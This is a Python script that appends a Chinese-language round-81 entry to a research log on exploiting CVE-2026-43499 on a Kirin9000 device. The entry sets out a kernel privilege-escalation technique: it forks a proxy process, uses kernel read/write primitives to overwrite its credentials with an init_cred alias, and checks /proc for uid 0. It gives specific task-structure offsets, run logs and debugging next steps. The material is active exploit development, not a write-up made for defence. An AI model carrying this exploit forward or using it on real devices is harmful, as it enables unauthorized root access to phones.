#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Append §81: the fresh-proxy L5 path runs end to end, but the in-process kread
returns poolsize's default while the same call from the shell works."""
import io
import os

LOG = r'E:\Kirin9000-43499\work\cve-2026-43499-revisit.md'

TEXT = r"""
---

## §81 第 81 轮：fresh-proxy 路径跑通了，但进程内 kread 不稳

### 81.1 设计（已实现 `GLK_L5_PROXY`）

在 L5 段里**当场 fork 一个替身**，它立刻成为链表尾
（`init_task.tasks.prev - 0x538` 就是它），然后：

```
lo   = kread32(init_task + 0x540)        # 1 次写
对 hi ∈ {0xffffff82, 0xffffff83, 0xffffff80, 0xffffff81}：   # 12 GiB 内存 ⇒ 只有四种
    task = (hi | lo) - 0x538
    写 *(task + 0x800) = init_cred 别名   # 1 次写
    读 /proc/<px>/status 的 Uid:          # **免费**，不走链
    uid == 0 → 写 *(task + pid_off) = PAGE_OFFSET，返回 Rooted
```

一次尝试 = 1 + ≤4 次写，验证完全免费；比"链表走查 4–6 次读"现实得多。

### 81.2 实跑：机制通了，数值不对

x2 / x4 / y1 三次运行里，循环、写、读都正常执行（日志里能看到逐个 hi 的尝试），
但两种失败模式：

**(a) 进程内 kread 读回 `0x1000`（= poolsize 的默认 4096）**

```
L5 proxy: pid=7569 tail_lo=0x00001000
L5 proxy: candidate task=0xffffff8200000ac8
L5 proxy: cred_ok=1 uid_now=2000
```

**同一个操作在 shell 里立刻就能读到指针**：

```
pool_scan.sh Z9 ffffff8003774ec0 ffffff8003bde5f0
  → poolsize 4096 -> 340144888   (= 0x1444_3F38 量级的线性映射指针低半)
```

⇒ 进程内那条路径和 shell 那条路径**有一处不同**，这是下一轮要单独查的头号问题
（怀疑点：`l5_write` 内部的 env 设置/`GLK_ONE_SHOT` 短路，或读 `/proc` 的时机）。

**(b) 高半猜错**

```
child_task=0xffffff8255ffeac0
L5 proxy: tail_lo=0xbe90c238
L5 proxy: candidate task=0xffffff82be90bd00     ← 低半正确，高半借用错了
L5 proxy: cred_ok=1 uid_now=2000                ← 写落地但打空
```

这一种正是"四种高半逐个试"要解决的；x4 当时还没实现这个循环。

### 81.3 下一轮

1. **修进程内 kread**：在 `kread32` 里把"写之前读到的 poolsize"和"写之后读到的 poolsize"
   都打印出来，直接看出是写没生效还是读太早；
2. 修好后用 fresh-proxy + 四种高半跑 L5（一次 ≈ 2 次写，验证免费）；
3. 若 (b) 仍失败，把四种高半的尝试顺序改成"先试与 `child_task` 相同的那个"。

### 81.4 本轮产物

| 文件 | 内容 |
|---|---|
| `ghostlock-app/.../cve_2026_43499_backend.cpp` | `GLK_L5_PROXY`（fork 替身 + 四种高半 + /proc 免费验证）（`patch_l5_proxy.py`、`patch_l5_proxy2.py`） |
| `_work/dev/l5_proxy.sh` / `l5_proxy2.sh` | 两种跑法 |
| `_work/px_x2.log` / `px_x4.log` / `py_y1.log` | 本轮证据 |
"""

with io.open(LOG, 'a', encoding='utf-8', newline='\n') as fh:
    fh.write(TEXT)

print('appended', len(TEXT), 'chars ->', os.path.getsize(LOG), 'bytes')
